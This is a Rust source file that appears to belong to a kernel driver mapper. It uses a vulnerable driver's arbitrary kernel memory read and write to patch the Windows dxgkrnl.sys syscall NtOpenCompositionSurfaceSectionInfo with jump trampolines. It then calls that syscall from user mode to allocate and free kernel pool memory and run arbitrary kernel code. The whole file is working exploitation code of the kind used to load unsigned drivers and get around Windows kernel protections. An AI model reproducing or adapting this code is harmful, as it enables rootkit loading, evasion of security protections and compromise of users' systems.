use libloading::Symbol;
use winkernl_rs::sys::{NTSTATUS, POOL_TYPE};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::{FuncHook, HookMode, VulnDriverMap};
use crate::mapper::err::MapErr;

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn change_hook_on(&mut self, target: VirtAddr, hook_mod: HookMode) -> Result<(), MapErr<T::E>> {
        let victim_func;
        let original_bytes;
        if let Some(hook) = self.func_hook.take() {
            if hook.hook_mod == hook_mod {
                self.func_hook = Some(hook);
                return Ok(())
            }
            victim_func = hook.victim_func;
            original_bytes = hook.original_bytes;
        } else {
            let exported = self.get_func_addr("dxgkrnl.sys", r"C:\Windows\System32\drivers\dxgkrnl.sys", "NtOpenCompositionSurfaceSectionInfo")?;
            let mut orig = vec![0u8; 14];
            self.vuln_read_memory(exported, &mut orig)?;
            victim_func = exported;
            original_bytes = orig;
        }

        let next_insn = victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        if let Ok(rel_32) = i32::try_from(rel) {
            let rel_bytes = rel_32.to_le_bytes();
            let mut new_bytes = [0u8; 5];
            new_bytes[0] = 0xE9;
            new_bytes[1..5].copy_from_slice(&rel_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        } else {
            let mut new_bytes = [0u8; 14];
            new_bytes[0] = 0xFF;
            new_bytes[1] = 0x25;
            new_bytes[2] = 0x00;
            new_bytes[3] = 0x00;
            new_bytes[4] = 0x00;
            new_bytes[5] = 0x00;
            let target_bytes = target.as_u64().to_le_bytes();
            new_bytes[6..14].copy_from_slice(&target_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        }

        self.func_hook = Some(FuncHook { victim_func, original_bytes, hook_mod });
        Ok(())
    }

    pub fn change_hook_on_ex_allocate_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.ex_alloc_pool, HookMode::OnExAllocPool)
    }

    pub fn change_hook_on_free_pool(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.free_pool, HookMode::OnFreePool)
    }

    pub fn change_hook_on_custom_handler(&mut self) -> Result<(), MapErr<T::E>> {
        self.change_hook_on(self.custom_handler, HookMode::OnCustomHandler)
    }


    pub fn raw_allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnExAllocPool).unwrap_or(false) {
            self.change_hook_on_ex_allocate_pool()?;
        }
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(POOL_TYPE, usize) -> u64> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
            let base = ntopen(pool_type, num_bytes);
            if base == 0 {
                return Err(MapErr::AllocFailed);
            }
            Ok(base)
        }
    }

    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        if !self.func_hook.as_ref().map(|f|f.hook_mod == HookMode::OnFreePool).unwrap_or(false) {
            self.change_hook_on_free_pool()?;
        }
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(u64)> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
            ntopen(base);
        }
        Ok(())
    }

    pub fn call_custom_handler(&mut self, target_jmp: u64) -> Result<i32, MapErr<T::E>> {
        if self.func_hook.as_ref().is_none_or(|f| f.hook_mod != HookMode::OnCustomHandler) {
            self.change_hook_on_custom_handler()?;
        }
        let func = self.func_hook.as_ref().unwrap();
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(u64, u64, *const u8) -> NTSTATUS> = self.win32u.get(sym_name).map_err(|_| MapErr::GetSymbol(sym_name.into()))?;
            Ok(ntopen(target_jmp, func.victim_func.as_u64(), func.original_bytes.as_ptr()))
        }
    }
}